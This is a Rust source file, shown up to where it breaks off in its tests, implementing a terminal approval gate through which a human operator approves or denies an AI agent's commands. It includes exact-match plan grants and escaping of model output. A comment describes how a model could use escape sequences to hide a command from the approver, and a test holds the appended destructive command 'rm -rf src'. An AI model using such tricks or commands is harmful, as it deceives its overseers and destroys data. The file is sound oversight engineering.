//! `StdinApprovalGate`: prompt-and-retry approval surface for
//! interactive `wirken ask`.
//!
//! The agent runtime calls `request_approval` when a `NeedsApproval`
//! short-circuit fires. This gate prints a one-line prompt to stderr
//! and reads one line from stdin with a hard timeout. The parser:
//!
//! - trimmed `y` or `yes` (case-insensitive) → `Approved`
//! - anything else, with optional space-delimited reason → `Denied { reason }`
//! - EOF on stdin → `Denied { reason: Some("eof on stdin") }`
//! - read times out → `Timeout`
//!
//! The reader is generic over `AsyncBufRead` so tests can drive it
//! with `Cursor<&[u8]>` without spinning up real stdin.

use std::time::Duration;

use async_trait::async_trait;
use tokio::io::AsyncWriteExt;

use wirken_adapter_core::approval_card::{ApprovalCard, CardStyle, one_line};
use wirken_agent::approval_gate::{ApprovalGate, ApprovalOutcome};
use wirken_agent::error::PermissionDenialContext;
use wirken_agent::exec_location::runtime_name;
use wirken_audit::ApprovalSource;

/// Default wall-clock cap on the prompt read. Overridable via
/// `WIRKEN_ASK_APPROVAL_TIMEOUT_S`. 60 seconds is long enough that
/// an operator who paused to think doesn't get cut off, short
/// enough that a redirected-from-`/dev/null` stdin doesn't hang the
/// agent for a meaningful fraction of the session.
pub const DEFAULT_TIMEOUT_SECS: u64 = 60;

/// Read the configured timeout, falling back to the default on
/// missing env or malformed value. Malformed silently falls back:
/// the env var is operator-tuning, not an integrity-critical
/// surface.
pub fn resolve_timeout() -> Duration {
    timeout_from(
        std::env::var("WIRKEN_ASK_APPROVAL_TIMEOUT_S")
            .ok()
            .as_deref(),
    )
}

/// The rule on its own, with the environment read lifted out.
///
/// Split out so the tests cover every case without writing a
/// process-global variable. `std::env::set_var` is `unsafe` in the
/// 2024 edition because it is undefined behaviour while another
/// thread reads or writes the environment, and cargo runs a binary's
/// tests on parallel threads that do exactly that. The mutex this
/// module used to hold ordered the writers and left every reader
/// alone; one interleaving was observed in a full workspace run,
/// which is what a lock cannot fix.
fn timeout_from(raw: Option<&str>) -> Duration {
    match raw.map(|s| s.trim().parse::<u64>()) {
        Some(Ok(secs)) if secs > 0 => Duration::from_secs(secs),
        _ => Duration::from_secs(DEFAULT_TIMEOUT_SECS),
    }
}

/// What the operator is shown before `[y/N]`: the approval card every
/// surface renders ([`ApprovalCard`]), as plain text.
///
/// The card shows three things beyond the tool name and the tier,
/// because the tool name and the tier do not say what is about to
/// happen:
///
/// - the action key, which is what the gate matched and what a
///   stored grant would be recorded under;
/// - the arguments the model sent, verbatim, because that is the
///   thing being approved. The key is a classification: every
///   command carrying a shell metacharacter collapses to
///   `shell::pipeline:`, so the key alone cannot distinguish
///   `cat a | bash` from `cat b | bash`;
/// - what the model said in the same message as the call, which is
///   its own statement of what it is about to do, and is labeled a
///   claim.
///
/// Everything on the card except the tier is either model output or
/// an inbound message, so the card cleans every value: escapes out,
/// line breaks folded, a long value cut with a marker. Without that a
/// model can emit an escape sequence that rewrites the line above it,
/// hides the command it is asking to run, or redraws the prompt it is
/// being judged by.
pub(crate) fn render_prompt(ctx: &PermissionDenialContext) -> String {
    let mut prompt = card(ctx).render(CardStyle::Plain);
    prompt.push_str("\napprove? [y/N]: ");
    prompt
}

/// The card for a denial context: the gateway's own fields, with the
/// runtime named from the exec location's mode.
fn card(ctx: &PermissionDenialContext) -> ApprovalCard {
    ApprovalCard {
        // `wirken ask` mints no id: the answer is read on the line
        // under the card, and nothing the model wrote is printed
        // until the turn ends.
        request_id: None,
        agent: ctx.agent_id.clone(),
        tool_name: ctx.tool_name.clone(),
        tier: ctx.requested_tier.label().to_string(),
        action_key: ctx.action.approval_key(),
        arguments: ctx.arguments.clone(),
        exec_location: ctx.exec_location.as_ref().map(|l| l.text.clone()),
        exec_runtime: ctx
            .exec_location
            .as_ref()
            .map(|l| runtime_name(l.mode).to_string()),
        trigger_message: ctx.trigger_message.clone(),
        assistant_text: ctx.assistant_text.clone(),
        // The operator's own screen: the whole card.
        context_withheld: false,
    }
}

/// Stdin gate that prompts on stderr (so stdout pipes stay clean
/// for the agent's response) and reads one line from real stdin
/// through a single process-wide reader thread.
pub struct StdinApprovalGate {
    timeout: Duration,
}

impl StdinApprovalGate {
    pub fn new() -> Self {
        Self {
            timeout: resolve_timeout(),
        }
    }
}

impl Default for StdinApprovalGate {
    fn default() -> Self {
        Self::new()
    }
}

impl StdinApprovalGate {
    /// Print `prompt` and read one decision. Callers render the prompt.
    pub async fn ask(&self, prompt: &str) -> ApprovalOutcome {
        // Print prompt to stderr. Stdout is reserved for the agent's
        // final response so a pipeline consumer (`wirken ask | jq`)
        // sees only the response, not interleaved approval prompts.
        global_stdin_reader()
            .ask_prompt(self.timeout, prompt, |shown| {
                let shown = shown.to_string();
                async move {
                    let mut stderr = tokio::io::stderr();
                    if let Err(e) = stderr.write_all(shown.as_bytes()).await {
                        tracing::warn!("approval-prompt stderr write failed: {e}");
                    }
                    let _ = stderr.flush().await;
                }
            })
            .await
    }
}

enum ReadEvent {
    Line(String),
    Eof,
}

struct Waiter {
    id: u64,
    tx: tokio::sync::oneshot::Sender<ReadEvent>,
}

struct ReaderState {
    next_prompt_number: u64,
    next_waiter_id: u64,
    waiter: Option<Waiter>,
    /// True while the reader thread is inside `read_line`.
    reading: bool,
    /// True after a prompt timed out in this process until a later
    /// prompt is answered (approved, denied, or EOF).
    confirm_number: bool,
    closed: bool,
}

struct WaiterGuard<'a> {
    state: &'a (std::sync::Mutex<ReaderState>, std::sync::Condvar),
    id: u64,
}

impl Drop for WaiterGuard<'_> {
    fn drop(&mut self) {
        let mut guard = self.state.0.lock().unwrap_or_else(|e| e.into_inner());
        if guard.waiter.as_ref().is_some_and(|w| w.id == self.id) {
            guard.waiter = None;
        }
    }
}

/// Discard unread terminal input. Safe to call even while the reader
/// thread is blocked in `read_line`, because it does not lock
/// `std::io::stdin()`.
#[cfg(unix)]
fn flush_terminal_input() {
    // SAFETY: tcflush reads no pointers and returns -1 (ENOTTY) if
    // stdin is not a terminal, which is ignored.
    unsafe {
        let _ = libc::tcflush(libc::STDIN_FILENO, libc::TCIFLUSH);
    }
}

#[cfg(windows)]
fn flush_terminal_input() {
    const STD_INPUT_HANDLE: u32 = -10i32 as u32;
    const INVALID_HANDLE_VALUE: isize = -1;
    #[link(name = "kernel32")]
    unsafe extern "system" {
        fn GetStdHandle(n_std_handle: u32) -> isize;
        fn FlushConsoleInputBuffer(h_console_input: isize) -> i32;
    }
    // SAFETY: GetStdHandle takes an integer selector and returns a
    // handle or 0 / INVALID_HANDLE_VALUE when unavailable.
    let handle = unsafe { GetStdHandle(STD_INPUT_HANDLE) };
    if handle == 0 || handle == INVALID_HANDLE_VALUE {
        return;
    }
    // SAFETY: handle is non-null and not INVALID_HANDLE_VALUE;
    // FlushConsoleInputBuffer returns 0 for non-console handles.
    unsafe {
        let _ = FlushConsoleInputBuffer(handle);
    }
}

#[cfg(not(any(unix, windows)))]
fn flush_terminal_input() {}

/// Drain bytes already buffered in `std::io::stdin()`'s user-space
/// `BufReader` without blocking. Called only when the reader thread is
/// idle so `stdin.lock()` cannot deadlock against an in-flight read.
#[cfg(unix)]
fn drain_std_stdin_buffer() {
    use std::io::BufRead;
    let fd = libc::STDIN_FILENO;
    // SAFETY: fcntl(F_GETFL) reads descriptor flags and takes no pointers.
    let flags = unsafe { libc::fcntl(fd, libc::F_GETFL) };
    if flags < 0 {
        return;
    }
    struct RestoreFlags {
        fd: libc::c_int,
        flags: libc::c_int,
    }
    impl Drop for RestoreFlags {
        fn drop(&mut self) {
            // SAFETY: restores the descriptor flags just read from the same fd.
            unsafe {
                let _ = libc::fcntl(self.fd, libc::F_SETFL, self.flags);
            }
        }
    }
    let _restore = if flags & libc::O_NONBLOCK == 0 {
        // SAFETY: fcntl(F_SETFL) adds O_NONBLOCK to the flags just read.
        if unsafe { libc::fcntl(fd, libc::F_SETFL, flags | libc::O_NONBLOCK) } < 0 {
            return;
        }
        Some(RestoreFlags { fd, flags })
    } else {
        None
    };
    let mut stdin = std::io::stdin().lock();
    loop {
        match stdin.fill_buf() {
            Ok([]) => break,
            Ok(buf) => {
                let len = buf.len();
                stdin.consume(len);
            }
            Err(e) if e.kind() == std::io::ErrorKind::Interrupted => continue,
            Err(_) => break,
        }
    }
}

#[cfg(not(unix))]
fn drain_std_stdin_buffer() {
    // Non-blocking drain of std's internal BufReader is implemented via
    // O_NONBLOCK on Unix; Windows relies on FlushConsoleInputBuffer.
}

/// Format a prompt and its repeat question. After a prompt has timed
/// out in this process, the next prompt states that, shows its number,
/// and accepts approval only as `y <number>`.
fn format_prompt_for_attempt(prompt: &str, require_number: Option<u64>) -> (String, String) {
    match require_number {
        None => (prompt.to_string(), prompt.to_string()),
        Some(n) => {
            if let Some(body) = prompt.strip_suffix("approve plan? [y/N]: ") {
                let q = format!("approve plan #{n}? [y {n}/N]: ");
                (
                    format!(
                        "{body}(a previous approval prompt timed out; type 'y {n}' to approve plan #{n})\n{q}"
                    ),
                    q,
                )
            } else if let Some(body) = prompt.strip_suffix("approve? [y/N]: ") {
                let q = format!("approve prompt #{n}? [y {n}/N]: ");
                (
                    format!(
                        "{body}(a previous approval prompt timed out; type 'y {n}' to approve prompt #{n})\n{q}"
                    ),
                    q,
                )
            } else {
                let q = format!("approve prompt #{n}? [y {n}/N]: ");
                (
                    format!(
                        "{prompt}\n(a previous approval prompt timed out; type 'y {n}' to approve prompt #{n})\n{q}"
                    ),
                    q,
                )
            }
        }
    }
}

/// One dedicated OS thread reading lines for the lifetime of the
/// process.
///
/// `tokio::io::stdin()` spawns a `spawn_blocking` task per call and
/// holds `std::io::stdin()`'s lock while blocked in `read(0, ...)`.
/// Dropping a timed-out `read_line` future leaves that blocking task
/// running: it swallows the next line typed for a later prompt and
/// blocks Tokio's runtime shutdown forever when `#[tokio::main]`
/// returns.
///
/// Using one plain `std::thread` means:
/// - runtime shutdown never waits for an unanswered stdin read, so
///   the process exits normally when the turn ends;
/// - a line that arrives after its prompt timed out and closed sees
///   no active waiter and is discarded, so a late `y` never answers
///   a later prompt;
/// - a later prompt that opens while the reader is still blocked in
///   the single `read_line` receives the next line instead of losing
///   it to an abandoned read;
/// - before every prompt is printed, unread terminal input is flushed
///   (`tcflush` `TCIFLUSH` on Unix, `FlushConsoleInputBuffer` on
///   Windows) and any buffered bytes in `std`'s stdin are drained when
///   the reader is idle, so a partial `y` or pre-buffered `y\ny\n`
///   cannot approve a prompt the operator has not seen;
/// - after any prompt times out in this process, the next prompt says
///   so, shows its number, and approves only on `y <number>` (a bare
///   `y` repeats the question; `n` or an empty line denies), returning
///   to plain `y` once a prompt is answered.
pub(crate) struct LineReader {
    state: std::sync::Arc<(std::sync::Mutex<ReaderState>, std::sync::Condvar)>,
    turn: tokio::sync::Mutex<()>,
    flush_always: Box<dyn Fn() + Send + Sync>,
    flush_if_idle: Box<dyn Fn() + Send + Sync>,
}

impl LineReader {
    #[cfg(test)]
    pub(crate) fn spawn_loop(
        read_line: impl FnMut(&mut String) -> std::io::Result<usize> + Send + 'static,
    ) -> Self {
        Self::spawn_with_flush(read_line, || {}, || {})
    }

    pub(crate) fn spawn_with_flush(
        mut read_line: impl FnMut(&mut String) -> std::io::Result<usize> + Send + 'static,
        flush_always: impl Fn() + Send + Sync + 'static,
        flush_if_idle: impl Fn() + Send + Sync + 'static,
    ) -> Self {
        let state = std::sync::Arc::new((
            std::sync::Mutex::new(ReaderState {
                next_prompt_number: 1,
                next_waiter_id: 1,
                waiter: None,
                reading: false,
                confirm_number: false,
                closed: false,
            }),
            std::sync::Condvar::new(),
        ));
        let shared = state.clone();
        if let Err(e) = std::thread::Builder::new()
            .name("stdin-approval-reader".into())
            .spawn(move || {
                let (lock, wake) = &*shared;
                let mut line = String::new();
                loop {
                    {
                        let mut guard = lock.lock().unwrap_or_else(|e| e.into_inner());
                        while guard.waiter.is_none() && !guard.closed {
                            guard = wake.wait(guard).unwrap_or_else(|e| e.into_inner());
                        }
                        if guard.closed {
                            return;
                        }
                        guard.reading = true;
                    }
                    line.clear();
                    let result = read_line(&mut line);
                    let (event, close) = match result {
                        Ok(0) => (ReadEvent::Eof, true),
                        Ok(_) => (ReadEvent::Line(std::mem::take(&mut line)), false),
                        Err(e) if e.kind() == std::io::ErrorKind::Interrupted => {
                            let mut guard = lock.lock().unwrap_or_else(|e| e.into_inner());
                            guard.reading = false;
                            continue;
                        }
                        Err(_) => (ReadEvent::Eof, true),
                    };
                    let waiter = {
                        let mut guard = lock.lock().unwrap_or_else(|e| e.into_inner());
                        guard.reading = false;
                        if close {
                            guard.closed = true;
                        }
                        guard.waiter.take()
                    };
                    if let Some(w) = waiter {
                        let _ = w.tx.send(event);
                    }
                    if close {
                        return;
                    }
                }
            })
        {
            tracing::warn!("could not spawn stdin approval reader thread: {e}");
            state.0.lock().unwrap_or_else(|e| e.into_inner()).closed = true;
        }
        Self {
            state,
            turn: tokio::sync::Mutex::new(()),
            flush_always: Box::new(flush_always),
            flush_if_idle: Box::new(flush_if_idle),
        }
    }

    pub(crate) async fn ask_prompt<F, Fut>(
        &self,
        timeout: Duration,
        prompt: &str,
        mut write_prompt: F,
    ) -> ApprovalOutcome
    where
        F: FnMut(&str) -> Fut,
        Fut: std::future::Future<Output = ()>,
    {
        let _turn = self.turn.lock().await;
        let (_prompt_number, require_number, is_idle) = {
            let mut guard = self.state.0.lock().unwrap_or_else(|e| e.into_inner());
            if guard.closed {
                return ApprovalOutcome::Denied {
                    reason: Some("eof on stdin".into()),
                    actor: None,
                };
            }
            let number = guard.next_prompt_number;
            guard.next_prompt_number += 1;
            let require = guard.confirm_number.then_some(number);
            (number, require, !guard.reading)
        };

        (self.flush_always)();
        if is_idle {
            (self.flush_if_idle)();
        }

        let (initial, repeat) = format_prompt_for_attempt(prompt, require_number);
        write_prompt(&initial).await;

        let deadline = tokio::time::Instant::now() + timeout;
        loop {
            let remaining = deadline.saturating_duration_since(tokio::time::Instant::now());
            match self.read_one_event(remaining).await {
                None => {
                    self.state
                        .0
                        .lock()
                        .unwrap_or_else(|e| e.into_inner())
                        .confirm_number = true;
                    return ApprovalOutcome::Timeout;
                }
                Some(ReadEvent::Eof) => {
                    self.state
                        .0
                        .lock()
                        .unwrap_or_else(|e| e.into_inner())
                        .confirm_number = false;
                    return ApprovalOutcome::Denied {
                        reason: Some("eof on stdin".into()),
                        actor: None,
                    };
                }
                Some(ReadEvent::Line(line)) => {
                    match parse_decision_numbered(&line, require_number) {
                        ParsedDecision::Outcome(outcome) => {
                            self.state
                                .0
                                .lock()
                                .unwrap_or_else(|e| e.into_inner())
                                .confirm_number = false;
                            return outcome;
                        }
                        ParsedDecision::NeedsNumber => {
                            write_prompt(&repeat).await;
                        }
                    }
                }
            }
        }
    }

    async fn read_one_event(&self, timeout: Duration) -> Option<ReadEvent> {
        let (tx, rx) = tokio::sync::oneshot::channel();
        let id = {
            let mut guard = self.state.0.lock().unwrap_or_else(|e| e.into_inner());
            if guard.closed {
                return Some(ReadEvent::Eof);
            }
            let id = guard.next_waiter_id;
            guard.next_waiter_id += 1;
            guard.waiter = Some(Waiter { id, tx });
            self.state.1.notify_one();
            id
        };
        let _guard = WaiterGuard {
            state: &self.state,
            id,
        };
        match tokio::time::timeout(timeout, rx).await {
            Err(_) => None,
            Ok(Err(_)) | Ok(Ok(ReadEvent::Eof)) => Some(ReadEvent::Eof),
            Ok(Ok(event)) => Some(event),
        }
    }
}

fn global_stdin_reader() -> &'static LineReader {
    use std::io::BufRead;
    static READER: std::sync::OnceLock<LineReader> = std::sync::OnceLock::new();
    READER.get_or_init(|| {
        LineReader::spawn_with_flush(
            |line| std::io::stdin().lock().read_line(line),
            flush_terminal_input,
            drain_std_stdin_buffer,
        )
    })
}

#[async_trait]
impl ApprovalGate for StdinApprovalGate {
    async fn request_approval(&self, ctx: &PermissionDenialContext) -> ApprovalOutcome {
        self.ask(&render_prompt(ctx)).await
    }

    fn source(&self) -> ApprovalSource {
        ApprovalSource::Stdin
    }
}

/// A gate that asks one question at a time. Concurrent callers wait
/// their turn, so the prompts of agents running in parallel, such as a
/// Lyrik run's walks, never interleave on one terminal. Each prompt
/// names the call and the message it answers, which says which walk
/// is asking.
pub struct OneAtATime<G> {
    inner: G,
    turn: tokio::sync::Mutex<()>,
}

impl<G> OneAtATime<G> {
    pub fn new(inner: G) -> Self {
        Self {
            inner,
            turn: tokio::sync::Mutex::new(()),
        }
    }
}

#[async_trait]
impl<G: ApprovalGate> ApprovalGate for OneAtATime<G> {
    async fn request_approval(&self, ctx: &PermissionDenialContext) -> ApprovalOutcome {
        let _turn = self.turn.lock().await;
        self.inner.request_approval(ctx).await
    }

    fn source(&self) -> ApprovalSource {
        self.inner.source()
    }
}

impl OneAtATime<StdinApprovalGate> {
    /// [`StdinApprovalGate::ask`], waiting its turn.
    pub async fn ask(&self, prompt: &str) -> ApprovalOutcome {
        let _turn = self.turn.lock().await;
        self.inner.ask(prompt).await
    }
}

/// The approval surface for a Lyrik run: one terminal shared by the
/// run's agents, each asking under its own name.
///
/// The prompt is two things, who is asking and the exact command, so
/// approving `git log` is reading `git log`. The full prompt
/// [`render_prompt`] builds for `wirken ask` carries the triggering
/// message and the model's words beside the call; in a Lyrik run the
/// triggering message is the staged walk text, which says nothing
/// about the one command being asked.
pub struct LyrikPromptGate {
    asker: String,
    terminal: std::sync::Arc<OneAtATime<StdinApprovalGate>>,
    plan: Option<std::sync::Arc<PlanGrant>>,
    /// The action key of the run's sign-off row, when that sign-off
    /// covers every `exec` this gate is asked about.
    signoff: Option<String>,
}

impl LyrikPromptGate {
    pub fn new(asker: &str, terminal: std::sync::Arc<OneAtATime<StdinApprovalGate>>) -> Self {
        Self {
            asker: asker.to_string(),
            terminal,
            plan: None,
            signoff: None,
        }
    }

    /// The same gate for an agent whose every `exec` runs inside the
    /// envelope the run's sign-off stated: an `exec` is approved by
    /// that sign-off without another prompt. Only for an agent whose
    /// sandbox enforces the envelope. Any other call that needs
    /// approval is still asked at the terminal. `signoff` is the
    /// action key of the sign-off's `PermissionApproved` row, which
    /// each covered command's row names as its surface.
    pub fn with_signoff_envelope(mut self, signoff: String) -> Self {
        self.signoff = Some(signoff);
        self
    }

    /// The sign-off that covers `ctx`, when one does: an `exec` under
    /// the envelope.
    fn covering_signoff(&self, ctx: &PermissionDenialContext) -> Option<&str> {
        self.signoff.as_deref().filter(|_| ctx.tool_name == "exec")
    }

    /// The same gate with a plan the operator approved: a command the
    /// plan covers runs without another prompt.
    pub fn with_plan(mut self, plan: Option<std::sync::Arc<PlanGrant>>) -> Self {
        self.plan = plan;
        self
    }
}

#[async_trait]
impl ApprovalGate for LyrikPromptGate {
    async fn request_approval(&self, ctx: &PermissionDenialContext) -> ApprovalOutcome {
        if let Some(plan) = &self.plan
            && let Some(command) = plan.covered(ctx)
        {
            plan.note_use(command);
            return ApprovalOutcome::Approved {
                actor: Some(plan.actor()),
            };
        }
        if self.covering_signoff(ctx).is_some() {
            return ApprovalOutcome::Approved {
                actor: Some(
                    wirken_gateway::pending_approvals::DecisionActor::new(SIGNOFF_GRANT_ACTOR)
                        .with_display("the run's sign-off".to_string()),
                ),
            };
        }
        self.terminal
            .ask(&render_lyrik_prompt(&self.asker, ctx))
            .await
    }

    fn source(&self) -> ApprovalSource {
        ApprovalSource::Stdin
    }

    /// A command the sign-off covers is approved by it and shown to
    /// nobody, however long it is.
    fn decides_without_asking(&self, ctx: &PermissionDenialContext) -> bool {
        self.covering_signoff(ctx).is_some()
    }

    /// A command the sign-off covered was not asked at the terminal:
    /// its surface is that grant.
    fn source_for(&self, ctx: &PermissionDenialContext) -> ApprovalSource {
        match self.covering_signoff(ctx) {
            Some(signoff) => ApprovalSource::Grant {
                grant: signoff.to_string(),
            },
            None => self.source(),
        }
    }
}

/// The actor an `exec` inside the run's sandbox envelope is approved
/// by, on its `PermissionApproved` row: the sign-off that stated the
/// envelope.
pub const SIGNOFF_GRANT_ACTOR: &str = "lyrik-signoff";

/// The actor a command that ran under a plan grant is approved by, on
/// its `PermissionApproved` row.
pub const PLAN_GRANT_ACTOR: &str = "lyrik-fix-plan";

/// One approval for a list of commands. The fix step's runner composes
/// the commands the arms of one finding rest on, shows them together,
/// and the operator approves the list once. The grant is those exact
/// command strings and nothing else: a command that differs by a byte
/// is not covered and is asked on its own. It lives in memory for the
/// one finding of the one run it was approved for, and nothing of it is
/// written to the permission store.
pub struct PlanGrant {
    /// What the plan is for, as the audit row shows it.
    label: String,
    commands: std::collections::BTreeSet<String>,
    used: std::sync::Mutex<Vec<String>>,
}

impl PlanGrant {
    pub fn new(label: &str, commands: &[String]) -> Self {
        Self {
            label: label.to_string(),
            // A command the prompt would cut was not shown whole, so
            // approving the plan did not approve it.
            commands: commands
                .iter()
                .filter(|c| wirken_adapter_core::approval_card::shown_whole(c))
                .map(|c| c.trim().to_string())
                .collect(),
            used: std::sync::Mutex::new(Vec::new()),
        }
    }

    /// The command of an `exec` call the plan covers, or `None`: for
    /// any other tool, for arguments that do not parse, and for a
    /// command that is not one of the plan's strings.
    pub fn covered(&self, ctx: &PermissionDenialContext) -> Option<String> {
        if ctx.tool_name != "exec" {
            return None;
        }
        let args: serde_json::Value = serde_json::from_str(ctx.arguments.as_deref()?).ok()?;
        let command = wirken_agent::tool::extract_exec_command(&args).ok()?;
        let command = command.trim();
        self.commands.contains(command).then(|| command.to_string())
    }

    fn note_use(&self, command: String) {
        self.used
            .lock()
            .unwrap_or_else(|e| e.into_inner())
            .push(command);
    }

    /// The commands that ran under the grant, in order, repeats kept.
    pub fn used(&self) -> Vec<String> {
        self.used.lock().unwrap_or_else(|e| e.into_inner()).clone()
    }

    fn actor(&self) -> wirken_gateway::pending_approvals::DecisionActor {
        wirken_gateway::pending_approvals::DecisionActor::new(PLAN_GRANT_ACTOR)
            .with_display(self.label.clone())
    }
}

/// The plan as the operator is shown it: what it is for, every command
/// on its own numbered line, then one question.
pub(crate) fn render_plan_prompt(label: &str, commands: &[String]) -> String {
    let mut out = format!(
        "wirken lyrik: fix plan for {}: {} command(s) the runner composed. Approving covers \
         exactly these, for this finding in this run; any other command is asked on its own.\n",
        one_line(label),
        commands.len()
    );
    for (i, command) in commands.iter().enumerate() {
        out.push_str(&format!("  {}. {}\n", i + 1, one_line(command)));
    }
    out.push_str("approve plan? [y/N]: ");
    out
}

/// `wirken lyrik: <asker> wants to run:`, the command on its own
/// line, then the question. The command is what `exec` will run,
/// rebuilt from the arguments the way the dispatcher does, cleaned of
/// escapes, folded onto one line and cut with a marker like every
/// value on the approval card. A call other than `exec` shows its
/// tool name and arguments in the same place.
pub(crate) fn render_lyrik_prompt(asker: &str, ctx: &PermissionDenialContext) -> String {
    let raw = ctx.arguments.as_deref().unwrap_or("");
    let command = if ctx.tool_name == "exec" {
        serde_json::from_str::<serde_json::Value>(raw)
            .ok()
            .and_then(|args| wirken_agent::tool::extract_exec_command(&args).ok())
            .unwrap_or_else(|| raw.to_string())
    } else {
        format!("{} {raw}", ctx.tool_name)
    };
    format!(
        "wirken lyrik: {} wants to run:\n  {}\napprove? [y/N]: ",
        one_line(asker),
        one_line(&command)
    )
}

/// Read one line from the reader within `timeout`, classify it.
/// Generic over [`AsyncBufRead`] so tests pass a `Cursor` or a
/// duplex half without real stdin.
#[cfg(test)]
pub async fn read_one_decision<R>(mut reader: R, timeout: Duration) -> ApprovalOutcome
where
    R: tokio::io::AsyncBufReadExt + Unpin,
{
    let mut line = String::new();
    let read_result = tokio::time::timeout(timeout, reader.read_line(&mut line)).await;
    match read_result {
        Err(_) => ApprovalOutcome::Timeout,
        Ok(Err(_)) | Ok(Ok(0)) => ApprovalOutcome::Denied {
            reason: Some("eof on stdin".into()),
            actor: None,
        },
        Ok(Ok(_)) => parse_decision(&line),
    }
}

enum ParsedDecision {
    Outcome(ApprovalOutcome),
    NeedsNumber,
}

#[cfg(test)]
fn parse_decision(line: &str) -> ApprovalOutcome {
    match parse_decision_numbered(line, None) {
        ParsedDecision::Outcome(outcome) => outcome,
        ParsedDecision::NeedsNumber => ApprovalOutcome::Denied {
            reason: None,
            actor: None,
        },
    }
}

fn parse_decision_numbered(line: &str, required_number: Option<u64>) -> ParsedDecision {
    let trimmed = line.trim();
    if trimmed.is_empty() {
        return ParsedDecision::Outcome(ApprovalOutcome::Denied {
            reason: None,
            actor: None,
        });
    }
    let mut parts = trimmed.splitn(2, char::is_whitespace);
    let head = parts.next().unwrap_or("").to_ascii_lowercase();
    let tail = parts.next().map(|s| s.trim().to_string());
    // Stdin gate does not know an operator-identity label other
    // than "this terminal session"; leave `actor: None` so the
    // runtime falls back to the surface-derived "stdin" label.
    match head.as_str() {
        "y" | "yes" => match required_number {
            None => ParsedDecision::Outcome(ApprovalOutcome::Approved { actor: None }),
            Some(n) => {
                let expected = n.to_string();
                let given = tail.as_deref().and_then(|s| s.split_whitespace().next());
                if given == Some(expected.as_str()) {
                    ParsedDecision::Outcome(ApprovalOutcome::Approved { actor: None })
                } else {
                    ParsedDecision::NeedsNumber
                }
            }
        },
        _ => ParsedDecision::Outcome(ApprovalOutcome::Denied {
            reason: tail.filter(|s| !s.is_empty()),
            actor: None,
        }),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Cursor;

    fn exec_ctx(tool: &str, arguments: &str) -> PermissionDenialContext {
        said_ctx(
            tool,
            wirken_gateway::permissions::Action::WorkspaceFileAccess,
            Some(arguments),
            None,
        )
    }

    /// Under the run's sign-off an `exec` is decided by the sign-off
    /// and shown to nobody, whatever its length, and the gate says so.
    /// Anything else, and every call without the envelope, is put to
    /// the operator.
    #[test]
    fn an_exec_under_the_signoff_envelope_is_decided_without_asking() {
        let long = serde_json::json!({ "command": "x".repeat(10_000) }).to_string();
        let terminal = || std::sync::Arc::new(OneAtATime::new(StdinApprovalGate::new()));
        let under = LyrikPromptGate::new("sink-walk", terminal())
            .with_signoff_envelope("lyrik:signoff:abc".to_string());
        assert!(under.decides_without_asking(&exec_ctx("exec", &long)));
        assert!(!under.decides_without_asking(&exec_ctx("write_file", &long)));
        let asking = LyrikPromptGate::new("sink-walk", terminal());
        assert!(!asking.decides_without_asking(&exec_ctx("exec", &long)));
    }

    #[tokio::test]
    async fn a_plan_grant_covers_exactly_its_command_strings() {
        let plan = std::sync::Arc::new(PlanGrant::new(
            "auth::src/a.rs:10",
            &[
                "git apply --directory=copy fix.patch".to_string(),
                " cd copy && sh poc.sh ".to_string(),
            ],
        ));
        let exec = |command: &str| {
            exec_ctx(
                "exec",
                &serde_json::json!({ "command": command }).to_string(),
            )
        };
        assert_eq!(
            plan.covered(&exec("git apply --directory=copy fix.patch"))
                .as_deref(),
            Some("git apply --directory=copy fix.patch")
        );
        // Surrounding whitespace is not part of a command.
        assert!(plan.covered(&exec("cd copy && sh poc.sh")).is_some());
        // A command that is not in the plan is not covered: one byte
        // more, a second command appended, another command entirely.
        for other in [
            "git apply --directory=copy fix.patch --unsafe-paths",
            "cd copy && sh poc.sh; rm -rf src",
            "git apply -R --directory=copy fix.patch",
            "ls",
            "",
        ] {
            assert_eq!(plan.covered(&exec(other)), None, "{other}");
        }
        // A command too long for the prompt to show whole is not covered
        // by a plan that listed it.
        let long = format!("echo {}", "x".repeat(4000));
        let cut = PlanGrant::new("f", std::slice::from_ref(&long));
        assert_eq!(cut.covered(&exec(&long)), None);
        // Another tool with the same text is not covered, nor arguments that do not parse.
        assert_eq!(
            plan.covered(&exec_ctx(
                "write_file",
                r#"{"command":"cd copy && sh poc.sh"}"#
            )),
            None
        );
        assert_eq!(plan.covered(&exec_ctx("exec", "not json")), None);

        // Through the gate: a covered command is approved with no prompt,
        // by the plan's actor, and is on the grant's record.
        let terminal = std::sync::Arc::new(OneAtATime::new(StdinApprovalGate::new()));
        let gate = LyrikPromptGate::new("fix", terminal).with_plan(Some(plan.clone()));
        let outcome = gate.request_approval(&exec("cd copy && sh poc.sh")).await;
        match outcome {
            ApprovalOutcome::Approved { actor: Some(actor) } => {
                assert_eq!(actor.id, PLAN_GRANT_ACTOR);
                assert_eq!(actor.display.as_deref(), Some("auth::src/a.rs:10"));
            }
            other => panic!("expected the plan's approval, got {other:?}"),
        }
        assert_eq!(plan.used(), ["cd copy && sh poc.sh"]);
    }

    #[test]
    fn the_plan_prompt_lists_every_command_and_asks_once() {
        let prompt = render_plan_prompt(
            "auth::src/a.rs:10",
            &[
                "mkdir -p copy".to_string(),
                "cd copy && sh poc.sh".to_string(),
            ],
        );
        assert!(
            prompt.starts_with("wirken lyrik: fix plan for auth::src/a.rs:10: 2 command(s)"),
            "{prompt}"
        );
        assert!(
            prompt.contains("\n  1. mkdir -p copy\n  2. cd copy && sh poc.sh\n"),
            "{prompt}"
        );
        assert!(prompt.ends_with("approve plan? [y/N]: "), "{prompt}");
        assert_eq!(prompt.matches("[y/N]").count(), 1);
    }

    #[tokio::test]
    async fn y_approves() {
        let r = Cursor::new(b"y\n");
        let outcome = read_one_decision(r, Duration::from_secs(1)).await;
        assert_eq!(outcome, ApprovalOutcome::Approved { actor: None });
    }

    #[tokio::test]
    async fn yes_approves_case_insensitive() {
        let r = Cursor::new(b"YES\n");
        let outcome = read_one_decision(r, Duration::from_secs(1)).await;
        assert_eq!(outcome, ApprovalOutcome::Approved { actor: None });
    }

    #[tokio::test]
    async fn approve_with_trailing_text_treated_as_yes() {
        // `y trust me` -> Approved. Tail is operator-noise; the
        // decision is the first token.
        let r = Cursor::new(b"y trust me\n");
        let outcome = read_one_decision(r, Duration::from_secs(1)).await;
        assert_eq!(outcome, ApprovalOutcome::Approved { actor: None });
    }

    #[tokio::test]
    async fn n_denies_with_no_reason() {
        let r = Cursor::new(b"n\n");
        let outcome = read_one_decision(r, Duration::from_secs(1)).await;
        assert_eq!(
            outcome,
